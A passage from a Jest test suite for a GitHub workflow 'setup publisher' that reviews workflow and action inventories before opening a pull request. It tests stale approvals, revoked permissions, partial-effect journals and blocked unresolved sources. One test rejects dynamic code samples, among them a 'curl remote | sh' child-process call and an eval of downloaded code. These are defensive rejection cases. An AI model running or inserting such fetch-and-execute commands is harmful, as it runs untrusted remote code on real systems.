  else await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'incompatible-producer' });
  expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
});
it('publisher-inventory-C35: drift during actual preview invalidates operation approval before delivery', async () => {
  const f = reviewedOperation(); f.present.mockImplementation(async () => {
    f.observed.target.baseSha = '8'.repeat(40); f.commits.set(f.observed.target.baseSha, f.observed.tree);
  });
  await expect(f.execute()).rejects.toMatchObject({ reason: 'stale' });
  expect(f.confirm).toHaveBeenCalledTimes(1); expect(f.apply).not.toHaveBeenCalled();
  expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
});
it.each(['tree', 'commit', 'branch'] as const)(
  'publisher-inventory-C36: a live default-ref movement after %s stops the next actual provider phase', async effect => {
    const f = fixture(), state = controlledDelivery(f, completed => {
      if (completed === effect) { f.observed.target.baseSha = '8'.repeat(40); f.commits.set(f.observed.target.baseSha, f.observed.tree); }
    });
    const directory = await mkdtemp(join(tmpdir(), 'publisher-inventory-ref-moved-'));
    try {
      const journal = new SetupPublisherJournalAdapter(directory);
      await expect(executeControlledInstallation(f, journal)).rejects.toMatchObject({ reason: 'stale', retained: { status: 'partial' } });
      const phases = ['tree', 'commit', 'branch'], count = phases.indexOf(effect) + 1;
      expect(f.request.mock.calls.filter(([route]) => route.startsWith('POST '))).toHaveLength(count);
      expect((await journal.load(state.operation))!.effects).toEqual(phases.slice(0, count));
    } finally { await rm(directory, { recursive: true, force: true }); }
  },
  30_000,
);
it('publisher-inventory-C37: a revoked purpose decision stops the actual next reinspection without delivery', async () => {
  const f = reviewedOperation(); f.present.mockImplementation(async () => { f.setReviews([]); });
  await expect(f.execute()).rejects.toMatchObject({ reason: 'stale' });
  expect(f.apply).not.toHaveBeenCalled();
  expect(f.request.mock.calls.filter(([r]) => r.endsWith('/reviews'))).toHaveLength(2);
  expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
});
it('publisher-inventory-C38: a fresh permission revocation invalidates the formerly approved source inventory', async () => {
  const f = reviewedOperation(); f.present.mockImplementation(async () => { f.setPermission({ permission: 'none', user: { id: 17, login: 'reviewer' } }); });
  await expect(f.execute()).rejects.toMatchObject({ reason: 'stale' });
  expect(f.apply).not.toHaveBeenCalled();
  expect(f.request.mock.calls.filter(([r, p]) => r.endsWith('/permission') && p.owner === 'owner' && p.username === 'reviewer')).toHaveLength(2);
});
it('publisher-inventory-C39: replacing the private credential session cannot reuse inventory operation approval', async () => {
  const f = reviewedOperation(); f.present.mockImplementation(async () => { f.credentials.replace('replacement-private-fixture'); });
  await expect(f.execute()).rejects.toMatchObject({ reason: 'stale' });
  expect(f.apply).not.toHaveBeenCalled();
  expect(f.request.mock.calls.filter(([r]) => r === 'GET /user')).toHaveLength(2);
});
// Durable partial-effect journals use real scratch files under parallel CI load.
it.each(['tree', 'commit', 'branch', 'pull-request'] as const)(
  'publisher-inventory-C41: revocation after %s retains every known durable effect and stops later dispatches', async effect => {
    const f = fixture(), state = controlledDelivery(f, completed => { if (completed === effect) f.setReviews([]); });
    const directory = await mkdtemp(join(tmpdir(), 'publisher-inventory-partial-'));
    try {
      const journal = new SetupPublisherJournalAdapter(directory);
      let stopped: SetupPublisherApplyError | undefined;
      try { await executeControlledInstallation(f, journal); }
      catch (error) { if (!(error instanceof SetupPublisherApplyError)) throw error; stopped = error; }
      expect(stopped).toMatchObject({ reason: 'stale', retained: { status: 'partial' } });
      const all = ['tree', 'commit', 'branch', 'pull-request'], expected = all.slice(0, all.indexOf(effect) + 1);
      expect(stopped!.retained.effects).toEqual(expected);
      expect(stopped!.retained.preparedTree).toBe(state.tree);
      if (effect !== 'tree') expect(stopped!.retained.preparedCommit).toBe(state.commit);
      if (effect === 'pull-request') expect(stopped!.retained.pullRequestNumber).toBe(73);
      const record = await journal.load(state.operation);
      expect(record).toEqual(stopped!.retained); expect(record!.uncertain).toBeUndefined();
      expect(f.request.mock.calls.filter(([route]) => route.startsWith('POST ')).map(([route]) => route)).toEqual([
        'POST /repos/{owner}/{repo}/git/trees', 'POST /repos/{owner}/{repo}/git/commits',
        'POST /repos/{owner}/{repo}/git/refs', 'POST /repos/{owner}/{repo}/pulls',
      ].slice(0, expected.length));
      expect(JSON.stringify(record)).not.toMatch(/private-inventory-fixture|private-source-fixture/u);
    } finally { await rm(directory, { recursive: true, force: true }); }
  }, 15_000,
);
it('publisher-inventory-recovery-C02: a failed save preserves the observed PR separately from the older durable record', async () => {
  const f = fixture(), state = controlledDelivery(f, effect => { if (effect === 'pull-request') f.setReviews([]); });
  const directory = await mkdtemp(join(tmpdir(), 'publisher-inventory-journal-failure-'));
  try {
    const saved = new SetupPublisherJournalAdapter(directory);
    const journal: SetupPublisherJournalPort = { load: id => saved.load(id), lock: id => saved.lock(id), save: async operation => {
      if (operation.pullRequestNumber === 73) throw new Error('Controlled observation persistence failure');
      await saved.save(operation);
    } };
    let stopped: SetupPublisherApplyError | undefined;
    try { await executeControlledInstallation(f, journal); }
    catch (error) { if (!(error instanceof SetupPublisherApplyError)) throw error; stopped = error; }
    expect(stopped).toMatchObject({ reason: 'journal', retained: { pullRequestNumber: 73,
      effects: ['tree', 'commit', 'branch', 'pull-request'] } });
    const durable = await saved.load(state.operation);
    expect(durable).toEqual(stopped!.lastPersisted);
    expect(durable).toMatchObject({ effects: ['tree', 'commit', 'branch'], uncertain: 'pull-request' });
    expect(durable!.pullRequestNumber).toBeUndefined();
    expect(f.request.mock.calls.filter(([route]) => route.startsWith('POST '))).toHaveLength(4);
  } finally { await rm(directory, { recursive: true, force: true }); }
}, 30_000);
it('publisher-inventory-C42: a valid old journal cannot manufacture a current inventory review during actual resume', async () => {
  const f = fixture(), operationId = '11111111-1111-4111-8111-111111111111';
  const directory = await mkdtemp(join(tmpdir(), 'publisher-inventory-old-journal-'));
  try {
    const journal = new SetupPublisherJournalAdapter(directory);
    await journal.save({ schemaVersion: 2, purpose: 'bugbot-status-publisher', operationId, repositoryId: 42, repository: 'owner/project',
      defaultBranch: 'main', baseSha: f.proposal.destination.head, sourceCommit: f.proposal.source.commit,
      planDigest: '0'.repeat(64), approvalDigest: '1'.repeat(64), actorId: 7, status: 'waiting-for-merge',
      effects: ['tree', 'commit', 'branch', 'pull-request'], preparedTree: 'a'.repeat(40), preparedCommit: 'b'.repeat(40), pullRequestNumber: 73 });
    const before = await readFile(join(directory, operationId + '.json')); f.setReviews([]);
    await expect(executeControlledInstallation(f, journal, true)).rejects.toMatchObject({ reason: 'inventory',
      blocked: { reason: 'review-required', operationId, repository: 'owner/project' }, retained: { pullRequestNumber: 73 } });
    expect(await readFile(join(directory, operationId + '.json'))).toEqual(before);
    expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
    expect((await journal.load(operationId))!.planDigest).toBe('0'.repeat(64));
  } finally { await rm(directory, { recursive: true, force: true }); }
});
it.each(['denied', 'foreign'] as const)(
  'publisher-inventory-recovery-C03: %s PR readback cannot manufacture a confirmed effect from the POST response', async failure => {
    const f = fixture(), state = controlledDelivery(f, () => undefined), original = f.request.getMockImplementation()!;
    let created = false;
    f.request.mockImplementation(async (route, parameters) => {
      if (route === 'GET /repos/{owner}/{repo}/pulls' && created) {
        if (failure === 'denied') throw { status: 403 };
        const result = await original(route, parameters), values = JSON.parse(JSON.stringify(result.data));
        values[0].head.repo.id = 999; return { data: values };
      }
      const result = await original(route, parameters);
      if (route === 'POST /repos/{owner}/{repo}/pulls') created = true;
      return result;
    });
    const directory = await mkdtemp(join(tmpdir(), 'publisher-inventory-unconfirmed-'));
    try {
      const journal = new SetupPublisherJournalAdapter(directory);
      await expect(executeControlledInstallation(f, journal)).rejects.toMatchObject({ reason: 'delivery',
        retained: { status: 'partial', effects: ['tree', 'commit', 'branch'], uncertain: 'pull-request' } });
      const durable = await journal.load(state.operation); expect(durable!.pullRequestNumber).toBeUndefined();
      expect(f.request.mock.calls.filter(([route]) => route === 'POST /repos/{owner}/{repo}/pulls')).toHaveLength(1);
      expect(f.request.mock.calls.filter(([route]) => route.startsWith('POST '))).toHaveLength(4);
    } finally { await rm(directory, { recursive: true, force: true }); }
  },
);
it('publisher-inventory-C49: actual source/destination/review readers and pure planner admit exact preview without injected verdicts', async () => {
  const f = fixture(), snapshot = await f.inspectComplete();
  expect(snapshot.inspection.installation.publisher).toEqual({ kind: 'absent', paths: [] });
  expect(snapshot.inspection.installation.inventoryReview).toMatchObject({ documentSha256: f.locator.documentSha256 });
  const plan = planSetupPublisherInstallation(f.proposal, snapshot.inspection, '11111111-1111-4111-8111-111111111111');
  expect(plan.status).toBe('review'); expect(plan.files.map(file => file.path)).toEqual([
    '.github/workflows/copilot_bugbot_status_card.yml', '.copilot/setup-manifest.json']);
  expect(plan.inventoryReview?.approvals).toEqual([{ reviewId: 101, actorId: 17, actorLogin: 'reviewer' }]);
  expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
});
it('publisher-inventory-C50: malformed actual provider review identity cannot reach a ready plan', async () => {
  const f = fixture(); f.setPermission({ permission: 'write', user: { id: 99, login: 'reviewer' } });
  await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'review-unavailable' });
  expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
});
it('publisher-inventory-C53: a changed authenticated decision changes the plan even when reviewed source bytes stay fixed', async () => {
  const f = fixture(), operation = '11111111-1111-4111-8111-111111111111';
  const first = planSetupPublisherInstallation(f.proposal, (await f.inspectComplete()).inspection, operation);
  f.setReviews([{ id: 102, user: { id: 17, login: 'reviewer', type: 'User' }, state: 'APPROVED',
    submitted_at: '2026-11-28T00:01:00Z', commit_id: head, body: marker(f.document) }]);
  const second = planSetupPublisherInstallation(f.proposal, (await f.inspectComplete()).inspection, operation);
  expect(second.files[0]).toEqual(first.files[0]); expect(second.digest).not.toBe(first.digest);
  expect(second.approvalDigest).not.toBe(first.approvalDigest);
  expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
});
it('publisher-inventory-C47: an unsupported new installed snapshot preserves the known old PR without offering a plan', async () => {
  const f = fixture(), operationId = '11111111-1111-4111-8111-111111111111';
  const old = planSetupPublisherInstallation(f.proposal, (await f.inspectComplete()).inspection, operationId);
  const retained: SetupPublisherOperation = { schemaVersion: 2, purpose: old.purpose, operationId, repositoryId: old.target.id,
    repository: `${old.target.owner}/${old.target.name}`, defaultBranch: old.target.defaultBranch, baseSha: old.target.baseSha,
    sourceCommit: old.sourceCommit, planDigest: old.digest, approvalDigest: old.approvalDigest!, actorId: old.actorId,
    status: 'waiting-for-merge', effects: ['tree', 'commit', 'branch', 'pull-request'], preparedTree: 'a'.repeat(40),
    preparedCommit: 'c'.repeat(40), pullRequestNumber: 73 };
  const path = '.copilot/AGENT_GUIDE.md'; expect(f.files.has(path)).toBe(true);
  f.files.set(path, f.files.get(path)! + '\nChanged outside its installation manifest.\n');
  const targetHead = 'd'.repeat(40), targetTree = f.retain(f.files);
  f.commits.set(targetHead, targetTree); f.observed.target.baseSha = targetHead; Object.assign(f.proposal.destination, { head: targetHead });
  f.document.destination.head = targetHead; f.document.destination.tree = f.observed.tree = targetTree;
  for (const unit of f.document.units) { unit.commit = targetHead; unit.tree = targetTree; }
  f.seal();
  const present = jest.fn(), confirm = jest.fn(), apply = jest.fn();
  const review = new ReviewSetupPublisherUseCase({ inspect: p => f.inspectComplete(p), present, confirm, active: () => true });
  await expect(review.execute({ proposal: f.proposal, operationId, dryRun: false, reviewedOperation: retained }, apply))
    .rejects.toMatchObject({ reason: 'planning', planFailure: 'installation-unsupported', retained });
  expect(present).not.toHaveBeenCalled(); expect(confirm).not.toHaveBeenCalled(); expect(apply).not.toHaveBeenCalled();
  expect(f.request.mock.calls.every(([r]) => r.startsWith('GET '))).toBe(true);
});
it.each(['evidence PR', 'document blob', 'unit blob', 'review list', 'review permission'] as const)(
  'publisher-inventory-recovery-C04: actual denied %s read preserves the actionable inventory cause', async fault => {
    const f = fixture(), present = jest.fn(), confirm = jest.fn(), apply = jest.fn(), original = f.request.getMockImplementation()!;
    const documentBlob = blob(canonicalPublisherInventoryJson(f.document)), unitBlob = f.document.units[0].blob;
    let inventoryStarted = false;
    f.request.mockImplementation(async (route, p) => {
      const evidence = route === 'GET /repos/{owner}/{repo}/pulls/{pull_number}' && p.repo === 'project';
      if (evidence) inventoryStarted = true;
      if (fault === 'evidence PR' && evidence || fault === 'document blob' && p.file_sha === documentBlob
        || fault === 'unit blob' && inventoryStarted && p.file_sha === unitBlob
        || fault === 'review list' && route.endsWith('/reviews')
        || fault === 'review permission' && p.repo === 'project' && route.endsWith('/permission')) throw { status: 403 };
      return original(route, p);
    });
    const review = new ReviewSetupPublisherUseCase({ inspect: p => f.inspectComplete(p), present, confirm, active: () => true });
    await expect(review.execute({ proposal: f.proposal, operationId: '11111111-1111-4111-8111-111111111111', dryRun: false }, apply))
      .rejects.toMatchObject({ reason: 'inventory', blocked: { reason: fault === 'unit blob' ? 'unresolved-closure' : 'review-unavailable' } });
    expect(present).not.toHaveBeenCalled(); expect(confirm).not.toHaveBeenCalled(); expect(apply).not.toHaveBeenCalled();
    expect(f.request.mock.calls.every(([r]) => r.startsWith('GET '))).toBe(true);
  });
it('publisher-inventory-C44: an explicit unresolved disposition remains blocked despite a current purpose approval', async () => {
  const f = fixture(); f.document.workflows[0].disposition = 'unresolved'; f.seal();
  await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  expect(f.request.mock.calls.some(([r]) => r.endsWith('/reviews'))).toBe(true);
  expect(f.request.mock.calls.every(([r]) => r.startsWith('GET '))).toBe(true);
});
it.each(['deep metadata', 'large metadata inventory'] as const)(
  'publisher-inventory-C06: the independent execution reader rejects %s without truncating source inspection', async fault => {
    let nested: unknown = 0;
    for (let n = 0; n < 70; n++) nested = { nested };
    const workflow = JSON.stringify({ on: 'push', extra: fault === 'deep metadata' ? nested : Array.from({ length: 10_001 }, () => 0),
      jobs: { inspect: { steps: [] } } });
    const f = fixture({ workflow });
    await expect(f.inspect()).rejects.toMatchObject({ reason: 'unresolved-closure' });
    expect(f.request.mock.calls.some(([r]) => r.endsWith('/reviews'))).toBe(false);
  });
it('publisher-inventory-C27: a recursive composite Action does not become a finite source closure', async () => {
  const action = `runs:\n  using: composite\n  steps:\n    - uses: owner/project/action@${'1'.repeat(40)}\n`;
  const f = fixture({ workflow: `on: push\njobs:\n  inspect:\n    steps:\n      - uses: owner/project/action@${'1'.repeat(40)}\n`,
    programs: [{ id: 'action', path: 'action/action.yml', kind: 'composite-action', content: action }],
    edges: [{ from: 'workflow-ci', to: 'action', role: 'uses:inspect:1' }, { from: 'action', to: 'action', role: 'uses:composite:1' }] });
  await expect(f.inspect()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  expect(f.request.mock.calls.some(([r]) => r.endsWith('/reviews'))).toBe(false);
});
const c28BoundAction = (fault: 'malformed default' | 'noncanonical manifest name' | 'valid') => fixture({
  workflow: `on: push\njobs:\n  inspect:\n    steps:\n      - uses: owner/project/action@${'1'.repeat(40)}\n`,
  programs: [{ id: 'action', path: fault === 'noncanonical manifest name' ? 'action/metadata.yml' : 'action/action.yml',
    kind: 'action', content: `${fault === 'malformed default' ? 'inputs: {mode: false}\n' : ''}runs: {using: node24, main: main.js}\n` },
  { id: 'main', path: 'action/main.js', kind: 'node-entrypoint', content: 'console.log("controlled");\n' }],
  edges: [{ from: 'workflow-ci', to: 'action', role: 'uses:inspect:1' }, { from: 'action', to: 'main', role: 'main' }],
});
it('publisher-inventory-C28: the otherwise identical bound action is accepted', async () => {
  await expect(c28BoundAction('valid').inspect()).resolves.toMatchObject({ approvals: [{ actorId: 17 }] });
});
it.each(['malformed default', 'noncanonical manifest name'] as const)(
  'publisher-inventory-C28: source identity cannot waive a %s', async fault => {
    const f = c28BoundAction(fault);
    await expect(f.inspect()).rejects.toMatchObject({ reason: 'unresolved-closure' });
    expect(f.request.mock.calls.some(([r]) => r.endsWith('/reviews'))).toBe(false);
  });
it('publisher-inventory-C28: unused source units are rejected before their blobs are fetched', async () => {
  const unused = 'console.log("unused");\n';
  const f = fixture({ programs: [{ id: 'unused', path: 'unused/main.js', kind: 'node-entrypoint', content: unused }], edges: [] });
  await expect(f.inspect()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  expect(f.request.mock.calls.some(([, p]) => p.file_sha === blob(unused))).toBe(false);
});
it('publisher-inventory-C28: deep bound paths stop before the shared tree-read limit is exceeded', async () => {
  const boundActions = (count: number) => {
    const actions = Array.from({ length: count }, (_, index) => {
      const directory = `deep-${index}/a/b/c/d/e/f/g/h`;
      return { id: `action-${index}`, path: `${directory}/action.yml`, directory };
    });
    return fixture({ workflow: `on: push\njobs:\n  inspect:\n    steps:\n${actions.map(action =>
      `      - uses: owner/project/${action.directory}@${'1'.repeat(40)}\n`).join('')}`,
    programs: actions.map(action => ({ id: action.id, path: action.path, kind: 'composite-action',
      content: `name: ${action.id}\nruns:\n  using: composite\n  steps: []\n` })),
    edges: actions.map((action, index) => ({ from: 'workflow-ci', to: action.id, role: `uses:inspect:${index + 1}` })) });
  };
  await expect(boundActions(8).inspect()).resolves.toMatchObject({ approvals: [{ actorId: 17 }] });
  const f = boundActions(32);
  await expect(f.inspect()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  expect(f.request.mock.calls.filter(([route]) => route.endsWith('/git/trees/{tree_sha}')).length)
    .toBeLessThanOrEqual(SETUP_PUBLISHER_INVENTORY_LIMITS.treeReads);
  expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
});
it('publisher-inventory-C28: aggregate tree entries stop inspection before review', async () => {
  const f = fixture(), root = f.document.destination.tree;
  const tree = f.trees.get(root) as { sha: string; truncated: boolean; tree: unknown[] };
  f.trees.set(root, { ...tree, tree: [...tree.tree, ...Array.from({ length: SETUP_PUBLISHER_INVENTORY_LIMITS.treeEntries },
    (_, index) => ({ path: `extra-${index}`, type: 'blob', mode: '100644', sha: 'a'.repeat(40), size: 0 }))] });
  await expect(f.inspect()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
});
it('publisher-inventory-C28: source and destination trees share the complete-reader budget', async () => {
  const f = fixture(), root = f.commits.get(f.observed.target.baseSha)!;
  const tree = f.trees.get(root) as { sha: string; truncated: boolean; tree: unknown[] };
  f.trees.set(root, { ...tree, tree: [...tree.tree, ...Array.from({ length: SETUP_PUBLISHER_INVENTORY_LIMITS.treeEntries - tree.tree.length },
    (_, index) => ({ path: `extra-${index}`, type: 'blob', mode: '100644', sha: 'a'.repeat(40), size: 0 }))] });
  await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  expect(f.request.mock.calls.filter(([route]) => route.endsWith('/pulls/{pull_number}'))).toHaveLength(1);
  expect(f.request.mock.calls.filter(([route, p]) => route.endsWith('/git/trees/{tree_sha}') && p.tree_sha === root)).toHaveLength(1);
  expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
});
it('publisher-inventory-C28: review-only tree comparison preserves collection exhaustion', async () => {
  const f = fixture(), root = f.commits.get(evidenceBase)!;
  const tree = f.trees.get(root) as { sha: string; truncated: boolean; tree: unknown[] };
  f.trees.set(root, { ...tree, tree: [...tree.tree, ...Array.from({ length: SETUP_PUBLISHER_INVENTORY_LIMITS.treeEntries },
    (_, index) => ({ path: `extra-${index}`, type: 'blob', mode: '100644', sha: 'a'.repeat(40), size: 0 }))] });
  await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  expect(f.request.mock.calls.filter(([route, p]) => route.endsWith('/git/trees/{tree_sha}') && p.tree_sha === root)).toHaveLength(1);
  expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
});
it('publisher-inventory-C28: human-policy tree lookup preserves collection exhaustion', async () => {
  const f = fixture(), root = f.document.destination.tree;
  const tree = f.trees.get(root) as { sha: string; truncated: boolean; tree: unknown[] };
  f.trees.set(root, { ...tree, tree: [...tree.tree, ...Array.from({ length: 1 + Math.ceil(SETUP_PUBLISHER_INVENTORY_LIMITS.treeEntries / 3) },
    (_, index) => ({ path: `extra-${index}`, type: 'blob', mode: '100644', sha: 'a'.repeat(40), size: 0 }))] });
  const review = new ReviewSetupPublisherUseCase({ inspect: p => f.inspectComplete(p), present: jest.fn(),
    confirm: jest.fn(), active: () => true });
  await expect(review.execute({ proposal: f.proposal, operationId: '11111111-1111-4111-8111-111111111111', dryRun: true },
    jest.fn())).rejects.toMatchObject({ reason: 'inventory', blocked: { reason: 'unresolved-closure' } });
  expect(f.request.mock.calls.filter(([route, p]) => route.endsWith('/git/trees/{tree_sha}') && p.tree_sha === root)).toHaveLength(3);
  expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
});
it.each([['non-joiner', '\u200c'], ['joiner', '\u200d']])(
  'publisher-inventory-C05: complete reader preserves valid %s in inventory text and workflow paths', async (_name, joiner) => {
    const workflow = `.github/workflows/ci${joiner}.yml`, f = fixture({ workflowPath: workflow });
    f.document.units[0].behavior = `Source ${joiner} identity remains exact.`;
    f.seal();
    await expect(f.inspectComplete()).resolves.toMatchObject({ inspection: { installation: {
      inventoryReview: { approvals: [{ actorId: 17 }], workflows: [{ path: workflow }] },
    } } });
  });
it('publisher-inventory-C27: a bare module without an authenticated source unit remains unresolved', async () => {
  const f = nodeAction("require('unreviewed-package');\n");
  await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  expect(f.request.mock.calls.some(([r]) => r.endsWith('/reviews'))).toBe(false);
});
it.each(['entrypoint declared as data', 'Node declared composite', 'composite steps not an array'] as const)(
  'publisher-inventory-C28: contradictory execution metadata cannot replace source closure: %s', async fault => {
    const f = fixture({ workflow: `on: push\njobs:\n  inspect:\n    steps:\n      - uses: owner/project/action@${'1'.repeat(40)}\n`,
      programs: [{ id: 'action', path: 'action/action.yml', kind: fault === 'entrypoint declared as data' ? 'action' : 'composite-action',
        content: fault === 'composite steps not an array' ? 'runs: {using: composite, steps: {}}\n' : 'runs: {using: node24, main: main.js}\n' },
      { id: 'main', path: 'action/main.js', kind: 'data-file', content: 'console.log("controlled");\n' }],
      edges: [{ from: 'workflow-ci', to: 'action', role: 'uses:inspect:1' }, { from: 'action', to: 'main', role: 'main' }] });
    await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
    expect(f.request.mock.calls.some(([r]) => r.endsWith('/reviews'))).toBe(false);
  });
it.each(['repository ID', 'repository name', 'owner ID', 'owner login'] as const)(
  'publisher-inventory-C30: live Variable metadata with changed %s never inherits prior target authority', async fault => {
    let reads = 0;
    const f = variableFixture({ response: (route, p, data) => {
      if (route !== 'GET /repos/{owner}/{repo}' || p.repo !== 'project' || ++reads !== 2) return data;
      const repository = data as { id: number; full_name: string; owner: { id: number; login: string } };
      if (fault === 'repository ID') return { ...repository, id: 999 };
      if (fault === 'repository name') return { ...repository, full_name: 'owner/another' };
      return { ...repository, owner: { ...repository.owner, ...(fault === 'owner ID' ? { id: 999 } : { login: 'another' }) } };
    } });
    await expect(f.inspect()).rejects.toMatchObject({ reason: 'unresolved-closure' });
    expect(reads).toBe(2); expect(f.request.mock.calls.some(([r]) => r.endsWith('/reviews'))).toBe(false);
  });
it('publisher-inventory-C51: complete reader and review cannot expose a plan from an exhausted review listing, even with an approval on page one', async () => {
  const f = fixture(), present = jest.fn(), confirm = jest.fn(), apply = jest.fn();
  f.setReviews([{ id: 101, user: { id: 17, login: 'reviewer', type: 'User' }, state: 'APPROVED',
    submitted_at: '2026-11-28T00:00:00Z', commit_id: head, body: marker(f.document) },
  ...Array.from({ length: 999 }, (_, n) => ({ id: n + 1000, user: { id: 18, login: 'pending-reviewer', type: 'User' },
    state: 'PENDING', submitted_at: null, commit_id: null, body: null }))]);
  const review = new ReviewSetupPublisherUseCase({ inspect: p => f.inspectComplete(p), present, confirm, active: () => true });
  await expect(review.execute({ proposal: f.proposal, operationId: '11111111-1111-4111-8111-111111111111', dryRun: false }, apply))
    .rejects.toMatchObject({ reason: 'inventory', blocked: { reason: 'review-unavailable' } });
  expect(f.request.mock.calls.filter(([r]) => r.endsWith('/reviews')).map(([, p]) => p.page)).toEqual([1, 2, 3, 4, 5, 6, 7, 8, 9, 10]);
  expect(f.request.mock.calls.some(([r, p]) => p.owner === 'owner' && r.endsWith('/permission'))).toBe(false);
  expect(present).not.toHaveBeenCalled(); expect(confirm).not.toHaveBeenCalled(); expect(apply).not.toHaveBeenCalled();
  expect(f.request.mock.calls.every(([r]) => r.startsWith('GET '))).toBe(true);
});
it('publisher-inventory-C54: complete compatible installed inventory reaches unchanged without approval, a journal or an empty PR', async () => {
  // This source fixture intentionally contains no writer. It proves the actual
  // exact-workflow/no-op route, not compatibility of the repository deployment.
  const baseline = setupPublisherFixture(), installed = baseline.inspection.source.workflow
    .replace('uses: ./', `uses: vypdev/copilot@${baseline.proposal.source.commit}`);
  const f = fixture({ workflow: installed, workflowPath: SETUP_PUBLISHER_WORKFLOW_PATH, programs: [],
    edges: [{ from: 'workflow-ci', to: 'publisher-action', role: 'uses:publish:1' },
      { from: 'publisher-action', to: 'publisher-main', role: 'main' }] });
  for (const [id, path, kind] of [['publisher-action', 'action.yml', 'action'],
    ['publisher-main', 'build/github_action/index.js', 'node-entrypoint']] as const) {
    const content = f.sourceFiles[path];
    f.document.units.push({ id, path, kind, repositoryId: 891781467, repository: 'vypdev/copilot',
      commit: f.proposal.source.commit, tree: '5'.repeat(40), mode: '100644', blob: blob(content), contentSha256: hash(content),
      behavior: 'Independent fixture review: the exact bound program has no status-card writer.' });
  }
  const source = f.document.units.find(u => u.id === 'workflow-ci')!;
  const anchor = { workflow: SETUP_PUBLISHER_WORKFLOW_PATH, job: 'publish', step: 1, input: 'with:single-action', origin: 'literal' as const };
  f.document.inputs.push({ id: publisherInventorySha256(anchor), ...anchor, sourceFingerprint: publisherInventorySha256({
    kind: 'publisher-inventory-input-source', source: { repositoryId: source.repositoryId, commit: source.commit,
      path: source.path, contentSha256: source.contentSha256 }, definition: 'publish_bugbot_status_card_action',
    effectiveEnvironment: {}, callerInputs: {}, variables: {} }) }); f.seal();
  const present = jest.fn(), confirm = jest.fn(), apply = jest.fn();
  const review = new ReviewSetupPublisherUseCase({ inspect: p => f.inspectComplete(p), present, confirm, active: () => true });
  const result = await review.execute({ proposal: f.proposal, operationId: '11111111-1111-4111-8111-111111111111', dryRun: false }, apply);
  expect(result).toMatchObject({ stage: 'unchanged', plan: { status: 'unchanged', files: [], approvalDigest: null,
    inventoryReview: { approvals: [{ actorId: 17 }] } } });
  expect(present).toHaveBeenCalledTimes(1); expect(confirm).not.toHaveBeenCalled(); expect(apply).not.toHaveBeenCalled();
  expect(f.request.mock.calls.every(([r]) => r.startsWith('GET '))).toBe(true);
});
it.each(['non-producer', 'serialized-producer'] as const)(
  'publisher-inventory-C55: positive foreign writer blocks the actual composed route despite an approved %s claim', async disposition => {
    const f = fixture({ workflow: 'on: push\njobs:\n  inspect:\n    steps:\n      - run: publish_bugbot_status_card_action\n' });
    f.document.workflows[0].disposition = disposition; f.seal();
    const present = jest.fn(), confirm = jest.fn(), apply = jest.fn();
    const review = new ReviewSetupPublisherUseCase({ inspect: p => f.inspectComplete(p), present, confirm, active: () => true });
    await expect(review.execute({ proposal: f.proposal, operationId: '11111111-1111-4111-8111-111111111111', dryRun: false }, apply))
      .rejects.toMatchObject({ reason: 'inventory', blocked: { reason: 'incompatible-producer' } });
    expect(present).not.toHaveBeenCalled(); expect(confirm).not.toHaveBeenCalled(); expect(apply).not.toHaveBeenCalled();
    expect(f.request.mock.calls.some(([r]) => r.endsWith('/reviews'))).toBe(false);
    expect(f.request.mock.calls.every(([r]) => r.startsWith('GET '))).toBe(true);
  });
it('binds every static Node import to the exact transitive Git source before admitting its review', async () => {
  const f = nodeAction("require('./helper.js');\n", 'console.log("helper");\n');
  await expect(f.inspect()).resolves.toMatchObject({ approvals: [{ actorId: 17 }] });
  f.document.edges = f.document.edges.filter(edge => edge.role !== 'import:1'); f.seal();
  await expect(f.inspect()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  for (const code of ["require(process.env.SELECTOR);", "const load = require; load('./helper.js');", "import('./' + process.env.SELECTOR);",
    "require('node:child_process').exec('curl remote | sh');", "eval('downloaded code');"]) {
    await expect(nodeAction(code).inspect()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  }
});
it('binds a composite inline shell callee through its action path rather than an assumed checkout', async () => {
  const action = 'name: Fixture\nruns:\n  using: composite\n  steps:\n    - run: node "$GITHUB_ACTION_PATH/main.js"\n      shell: bash\n';
  const f = fixture({ workflow: `on: push\njobs:\n  inspect:\n    steps:\n      - uses: owner/project/action@${'1'.repeat(40)}\n`,
    programs: [{ id: 'action', path: 'action/action.yml', kind: 'composite-action', content: action },
      { id: 'inline', path: 'action/action.yml', kind: 'shell-program', content: action },
      { id: 'main', path: 'action/main.js', kind: 'node-entrypoint', content: 'console.log("bound program");\n' }],
    edges: [{ from: 'workflow-ci', to: 'action', role: 'uses:inspect:1' },
      { from: 'action', to: 'inline', role: 'run:composite:1' }, { from: 'inline', to: 'main', role: 'program:1' }] });
  await expect(f.inspect()).resolves.toMatchObject({ approvals: [{ actorId: 17 }] });
  f.document.edges = f.document.edges.filter(e => e.role !== 'program:1'); f.seal();
  await expect(f.inspect()).rejects.toMatchObject({ reason: 'unresolved-closure' });
});
it.each(['ordered', 'swapped'] as const)('publisher-inventory-C29: composite shell binds two callees in command order: %s', async order => {
